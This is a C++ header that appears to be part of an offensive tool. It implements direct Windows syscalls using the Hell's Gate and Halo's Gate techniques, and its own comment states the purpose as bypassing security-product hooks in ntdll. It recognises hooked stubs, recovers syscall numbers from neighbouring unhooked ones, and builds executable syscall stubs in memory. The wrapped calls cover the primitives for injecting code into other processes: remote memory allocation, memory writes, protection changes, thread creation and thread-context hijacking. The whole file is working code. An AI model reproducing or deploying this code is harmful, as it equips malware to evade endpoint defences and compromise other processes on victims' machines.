#pragma once
// syscalls.hpp - direct syscall stubs (x64) with Hell's Gate + Halo's Gate SSN resolution.
// Avoids userland hooks on ntdll by calling syscall instruction directly.

#include "nt_min.hpp"
#include <cstdio>
#include <cstring>

namespace stealth {

struct SyscallEntry {
    const char* name;
    void* ntdll_export;
    WORD ssn;
    bool ok;
};

struct ExportItem { const char* name; void* addr; };

class Syscalls {
public:
    Syscalls() = default;

    bool init() {
        HMODULE ntdll = GetModuleHandleA("ntdll.dll");
        if (!ntdll) ntdll = LoadLibraryA("ntdll.dll");
        if (!ntdll) return false;
        ntdll_ = (uint8_t*)ntdll;

        auto dos = (IMAGE_DOS_HEADER*)ntdll_;
        auto nt = (IMAGE_NT_HEADERS*)(ntdll_ + dos->e_lfanew);
        auto& exp_dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
        if (!exp_dir.VirtualAddress) return false;

        auto exp = (IMAGE_EXPORT_DIRECTORY*)(ntdll_ + exp_dir.VirtualAddress);
        auto names = (DWORD*)(ntdll_ + exp->AddressOfNames);
        auto ords = (WORD*)(ntdll_ + exp->AddressOfNameOrdinals);
        auto funcs = (DWORD*)(ntdll_ + exp->AddressOfFunctions);

        ExportItem items[1024];
        size_t count = 0;
        for (DWORD i = 0; i < exp->NumberOfNames && count < 1024; ++i) {
            const char* n = (const char*)(ntdll_ + names[i]);
            if (n[0] == 'Z' && n[1] == 'w') {
                WORD ord = ords[i];
                items[count++] = { n, (void*)(ntdll_ + funcs[ord]) };
            }
        }
        for (size_t i = 0; i < count; ++i) {
            for (size_t j = i + 1; j < count; ++j) {
                if (items[j].addr < items[i].addr) { auto t = items[i]; items[i] = items[j]; items[j] = t; }
            }
        }

        resolve_one(zw_open_process_, "ZwOpenProcess", items, count);
        resolve_one(zw_allocate_virtual_memory_, "ZwAllocateVirtualMemory", items, count);
        resolve_one(zw_write_virtual_memory_, "ZwWriteVirtualMemory", items, count);
        resolve_one(zw_read_virtual_memory_, "ZwReadVirtualMemory", items, count);
        resolve_one(zw_protect_virtual_memory_, "ZwProtectVirtualMemory", items, count);
        resolve_one(zw_create_thread_ex_, "ZwCreateThreadEx", items, count);
        resolve_one(zw_get_context_thread_, "ZwGetContextThread", items, count);
        resolve_one(zw_set_context_thread_, "ZwSetContextThread", items, count);
        resolve_one(zw_resume_thread_, "ZwResumeThread", items, count);
        resolve_one(zw_suspend_thread_, "ZwSuspendThread", items, count);
        resolve_one(zw_query_information_process_, "ZwQueryInformationProcess", items, count);
        resolve_one(zw_free_virtual_memory_, "ZwFreeVirtualMemory", items, count);
        resolve_one(zw_close_, "ZwClose", items, count);

        stub_pool_ = (uint8_t*)VirtualAlloc(nullptr, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!stub_pool_) return false;
        stub_cursor_ = stub_pool_;

        build_stub(stub_ZwOpenProcess_, zw_open_process_.ssn);
        build_stub(stub_ZwAllocateVirtualMemory_, zw_allocate_virtual_memory_.ssn);
        build_stub(stub_ZwWriteVirtualMemory_, zw_write_virtual_memory_.ssn);
        build_stub(stub_ZwReadVirtualMemory_, zw_read_virtual_memory_.ssn);
        build_stub(stub_ZwProtectVirtualMemory_, zw_protect_virtual_memory_.ssn);
        build_stub(stub_ZwCreateThreadEx_, zw_create_thread_ex_.ssn);
        build_stub(stub_ZwGetContextThread_, zw_get_context_thread_.ssn);
        build_stub(stub_ZwSetContextThread_, zw_set_context_thread_.ssn);
        build_stub(stub_ZwResumeThread_, zw_resume_thread_.ssn);
        build_stub(stub_ZwSuspendThread_, zw_suspend_thread_.ssn);
        build_stub(stub_ZwQueryInformationProcess_, zw_query_information_process_.ssn);
        build_stub(stub_ZwFreeVirtualMemory_, zw_free_virtual_memory_.ssn);
        build_stub(stub_ZwClose_, zw_close_.ssn);

        DWORD old = 0;
        VirtualProtect(stub_pool_, 4096, PAGE_EXECUTE_READ, &old);
        FlushInstructionCache(GetCurrentProcess(), stub_pool_, 4096);

        pNtOpenProcess_ = (fn_NtOpenProcess)stub_ZwOpenProcess_;
        pNtAllocateVirtualMemory_ = (fn_NtAllocateVirtualMemory)stub_ZwAllocateVirtualMemory_;
        pNtWriteVirtualMemory_ = (fn_NtWriteVirtualMemory)stub_ZwWriteVirtualMemory_;
        pNtReadVirtualMemory_ = (fn_NtReadVirtualMemory)stub_ZwReadVirtualMemory_;
        pNtProtectVirtualMemory_ = (fn_NtProtectVirtualMemory)stub_ZwProtectVirtualMemory_;
        pNtCreateThreadEx_ = (fn_NtCreateThreadEx)stub_ZwCreateThreadEx_;
        pNtGetContextThread_ = (fn_NtGetContextThread)stub_ZwGetContextThread_;
        pNtSetContextThread_ = (fn_NtSetContextThread)stub_ZwSetContextThread_;
        pNtResumeThread_ = (fn_NtResumeThread)stub_ZwResumeThread_;
        pNtSuspendThread_ = (fn_NtSuspendThread)stub_ZwSuspendThread_;
        pNtQueryInformationProcess_ = (fn_NtQueryInformationProcess)stub_ZwQueryInformationProcess_;
        pNtFreeVirtualMemory_ = (fn_NtFreeVirtualMemory)stub_ZwFreeVirtualMemory_;
        pNtClose_ = (fn_NtClose)stub_ZwClose_;

        ok_ = true;
        return zw_open_process_.ok && zw_allocate_virtual_memory_.ok && zw_write_virtual_memory_.ok &&
               zw_protect_virtual_memory_.ok && zw_create_thread_ex_.ok && zw_read_virtual_memory_.ok;
    }

    bool ok() const { return ok_; }

    NTSTATUS NtOpenProcess(PHANDLE ProcessHandle, ACCESS_MASK DesiredAccess, POBJECT_ATTRIBUTES ObjectAttributes, CLIENT_ID* ClientId) {
        return pNtOpenProcess_(ProcessHandle, DesiredAccess, ObjectAttributes, ClientId);
    }
    NTSTATUS NtAllocateVirtualMemory(HANDLE ProcessHandle, PVOID* BaseAddress, ULONG_PTR ZeroBits, PSIZE_T RegionSize, ULONG AllocationType, ULONG Protect) {
        return pNtAllocateVirtualMemory_(ProcessHandle, BaseAddress, ZeroBits, RegionSize, AllocationType, Protect);
    }
    NTSTATUS NtWriteVirtualMemory(HANDLE ProcessHandle, PVOID BaseAddress, PVOID Buffer, SIZE_T NumberOfBytesToWrite, PSIZE_T NumberOfBytesWritten) {
        return pNtWriteVirtualMemory_(ProcessHandle, BaseAddress, Buffer, NumberOfBytesToWrite, NumberOfBytesWritten);
    }
    NTSTATUS NtReadVirtualMemory(HANDLE ProcessHandle, PVOID BaseAddress, PVOID Buffer, SIZE_T NumberOfBytesToRead, PSIZE_T NumberOfBytesRead) {
        return pNtReadVirtualMemory_(ProcessHandle, BaseAddress, Buffer, NumberOfBytesToRead, NumberOfBytesRead);
    }
    NTSTATUS NtProtectVirtualMemory(HANDLE ProcessHandle, PVOID* BaseAddress, PSIZE_T RegionSize, ULONG NewProtect, PULONG OldProtect) {
        return pNtProtectVirtualMemory_(ProcessHandle, BaseAddress, RegionSize, NewProtect, OldProtect);
    }
    NTSTATUS NtCreateThreadEx(PHANDLE ThreadHandle, ACCESS_MASK DesiredAccess, PVOID ObjectAttributes, HANDLE ProcessHandle, PVOID StartRoutine, PVOID Argument, ULONG CreateFlags, SIZE_T ZeroBits, SIZE_T StackSize, SIZE_T MaximumStackSize, PVOID AttributeList) {
        return pNtCreateThreadEx_(ThreadHandle, DesiredAccess, ObjectAttributes, ProcessHandle, StartRoutine, Argument, CreateFlags, ZeroBits, StackSize, MaximumStackSize, AttributeList);
    }
    NTSTATUS NtGetContextThread(HANDLE ThreadHandle, CONTEXT* Context) { return pNtGetContextThread_(ThreadHandle, Context); }
    NTSTATUS NtSetContextThread(HANDLE ThreadHandle, CONTEXT* Context) { return pNtSetContextThread_(ThreadHandle, Context); }
    NTSTATUS NtResumeThread(HANDLE ThreadHandle, PULONG PreviousSuspendCount) { return pNtResumeThread_(ThreadHandle, PreviousSuspendCount); }
    NTSTATUS NtSuspendThread(HANDLE ThreadHandle, PULONG PreviousSuspendCount) { return pNtSuspendThread_(ThreadHandle, PreviousSuspendCount); }
    NTSTATUS NtQueryInformationProcess(HANDLE ProcessHandle, DWORD ProcessInformationClass, PVOID ProcessInformation, ULONG ProcessInformationLength, PULONG ReturnLength) {
        return pNtQueryInformationProcess_(ProcessHandle, ProcessInformationClass, ProcessInformation, ProcessInformationLength, ReturnLength);
    }
    NTSTATUS NtFreeVirtualMemory(HANDLE ProcessHandle, PVOID* BaseAddress, PSIZE_T RegionSize, ULONG FreeType) {
        return pNtFreeVirtualMemory_(ProcessHandle, BaseAddress, RegionSize, FreeType);
    }
    NTSTATUS NtClose(HANDLE Handle) { return pNtClose_(Handle); }

    WORD ssn_alloc() const { return zw_allocate_virtual_memory_.ssn; }
    WORD ssn_protect() const { return zw_protect_virtual_memory_.ssn; }

    void report() const {
        auto p = [&](const char* name, const SyscallEntry& e) {
            std::fprintf(stderr, "[syscall] %-28s ssn=0x%04X %s\n", name, (unsigned)e.ssn, e.ok ? "OK" : "FAIL");
        };
        p("ZwOpenProcess", zw_open_process_);
        p("ZwAllocateVirtualMemory", zw_allocate_virtual_memory_);
        p("ZwWriteVirtualMemory", zw_write_virtual_memory_);
        p("ZwReadVirtualMemory", zw_read_virtual_memory_);
        p("ZwProtectVirtualMemory", zw_protect_virtual_memory_);
        p("ZwCreateThreadEx", zw_create_thread_ex_);
        p("ZwGetContextThread", zw_get_context_thread_);
        p("ZwSetContextThread", zw_set_context_thread_);
        p("ZwResumeThread", zw_resume_thread_);
        p("ZwSuspendThread", zw_suspend_thread_);
        p("ZwQueryInformationProcess", zw_query_information_process_);
        p("ZwFreeVirtualMemory", zw_free_virtual_memory_);
        p("ZwClose", zw_close_);
    }

private:
    using fn_NtOpenProcess = NTSTATUS(NTAPI*)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, CLIENT_ID*);
    using fn_NtAllocateVirtualMemory = NTSTATUS(NTAPI*)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
    using fn_NtWriteVirtualMemory = NTSTATUS(NTAPI*)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
    using fn_NtReadVirtualMemory = NTSTATUS(NTAPI*)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
    using fn_NtProtectVirtualMemory = NTSTATUS(NTAPI*)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
    using fn_NtCreateThreadEx = NTSTATUS(NTAPI*)(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
    using fn_NtGetContextThread = NTSTATUS(NTAPI*)(HANDLE, CONTEXT*);
    using fn_NtSetContextThread = NTSTATUS(NTAPI*)(HANDLE, CONTEXT*);
    using fn_NtResumeThread = NTSTATUS(NTAPI*)(HANDLE, PULONG);
    using fn_NtSuspendThread = NTSTATUS(NTAPI*)(HANDLE, PULONG);
    using fn_NtQueryInformationProcess = NTSTATUS(NTAPI*)(HANDLE, DWORD, PVOID, ULONG, PULONG);
    using fn_NtFreeVirtualMemory = NTSTATUS(NTAPI*)(HANDLE, PVOID*, PSIZE_T, ULONG);
    using fn_NtClose = NTSTATUS(NTAPI*)(HANDLE);

    void resolve_one(SyscallEntry& entry, const char* name, ExportItem* items, size_t count) {
        entry.name = name;
        entry.ntdll_export = nullptr;
        entry.ssn = 0xFFFF;
        entry.ok = false;
        for (size_t i = 0; i < count; ++i) {
            if (std::strcmp(items[i].name, name) == 0) { entry.ntdll_export = items[i].addr; break; }
        }
        if (!entry.ntdll_export) return;
        entry.ssn = resolve_ssn((uint8_t*)entry.ntdll_export, items, count, (uint8_t*)entry.ntdll_export);
        entry.ok = (entry.ssn != 0xFFFF);
    }

    static bool is_hooked(const uint8_t* p) {
        if (p[0] == 0xE9) return true;
        if (p[0] == 0xFF && p[1] == 0x25) return true;
        if (p[0] == 0xCC) return true;
        if (p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1 && p[3] == 0xB8) return false;
        return true;
    }

    static WORD read_ssn(const uint8_t* p) {
        if (p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1 && p[3] == 0xB8) {
            return (WORD)(p[4] | (p[5] << 8));
        }
        return 0xFFFF;
    }

    static WORD resolve_ssn(uint8_t* fn, ExportItem* items, size_t count, uint8_t* self) {
        if (!is_hooked(fn)) return read_ssn(fn);
        size_t idx = count;
        for (size_t i = 0; i < count; ++i) { if ((uint8_t*)items[i].addr == self) { idx = i; break; } }
        if (idx == count) return 0xFFFF;
        for (int d = 1; d < 32 && (idx + d) < count; ++d) {
            uint8_t* n = (uint8_t*)items[idx + d].addr;
            if (!is_hooked(n)) {
                WORD nssn = read_ssn(n);
                if (nssn != 0xFFFF && nssn >= (WORD)d) return (WORD)(nssn - d);
            }
        }
        for (int d = 1; d < 32 && idx >= (size_t)d; ++d) {
            uint8_t* n = (uint8_t*)items[idx - d].addr;
            if (!is_hooked(n)) {
                WORD nssn = read_ssn(n);
                if (nssn != 0xFFFF) return (WORD)(nssn + d);
            }
        }
        return 0xFFFF;
    }

    void build_stub(void*& out, WORD ssn) {
        uint8_t* p = stub_cursor_;
        p[0] = 0x4C; p[1] = 0x8B; p[2] = 0xD1;
        p[3] = 0xB8; p[4] = (uint8_t)(ssn & 0xFF); p[5] = (uint8_t)((ssn >> 8) & 0xFF); p[6] = 0x00; p[7] = 0x00;
        p[8] = 0x0F; p[9] = 0x05;
        p[10] = 0xC3;
        out = (void*)p;
        stub_cursor_ += 16;
    }

    uint8_t* ntdll_ = nullptr;
    uint8_t* stub_pool_ = nullptr;
    uint8_t* stub_cursor_ = nullptr;
    bool ok_ = false;

    SyscallEntry zw_open_process_{};
    SyscallEntry zw_allocate_virtual_memory_{};
    SyscallEntry zw_write_virtual_memory_{};
    SyscallEntry zw_read_virtual_memory_{};
    SyscallEntry zw_protect_virtual_memory_{};
    SyscallEntry zw_create_thread_ex_{};
    SyscallEntry zw_get_context_thread_{};
    SyscallEntry zw_set_context_thread_{};
    SyscallEntry zw_resume_thread_{};
    SyscallEntry zw_suspend_thread_{};
    SyscallEntry zw_query_information_process_{};
    SyscallEntry zw_free_virtual_memory_{};
    SyscallEntry zw_close_{};

    void* stub_ZwOpenProcess_ = nullptr;
    void* stub_ZwAllocateVirtualMemory_ = nullptr;
    void* stub_ZwWriteVirtualMemory_ = nullptr;
    void* stub_ZwReadVirtualMemory_ = nullptr;
    void* stub_ZwProtectVirtualMemory_ = nullptr;
    void* stub_ZwCreateThreadEx_ = nullptr;
    void* stub_ZwGetContextThread_ = nullptr;
    void* stub_ZwSetContextThread_ = nullptr;
    void* stub_ZwResumeThread_ = nullptr;
    void* stub_ZwSuspendThread_ = nullptr;
    void* stub_ZwQueryInformationProcess_ = nullptr;
    void* stub_ZwFreeVirtualMemory_ = nullptr;
    void* stub_ZwClose_ = nullptr;

    fn_NtOpenProcess pNtOpenProcess_ = nullptr;
    fn_NtAllocateVirtualMemory pNtAllocateVirtualMemory_ = nullptr;
    fn_NtWriteVirtualMemory pNtWriteVirtualMemory_ = nullptr;
    fn_NtReadVirtualMemory pNtReadVirtualMemory_ = nullptr;
    fn_NtProtectVirtualMemory pNtProtectVirtualMemory_ = nullptr;
    fn_NtCreateThreadEx pNtCreateThreadEx_ = nullptr;
    fn_NtGetContextThread pNtGetContextThread_ = nullptr;
    fn_NtSetContextThread pNtSetContextThread_ = nullptr;
    fn_NtResumeThread pNtResumeThread_ = nullptr;
    fn_NtSuspendThread pNtSuspendThread_ = nullptr;
    fn_NtQueryInformationProcess pNtQueryInformationProcess_ = nullptr;
    fn_NtFreeVirtualMemory pNtFreeVirtualMemory_ = nullptr;
    fn_NtClose pNtClose_ = nullptr;
};

} // namespace stealth
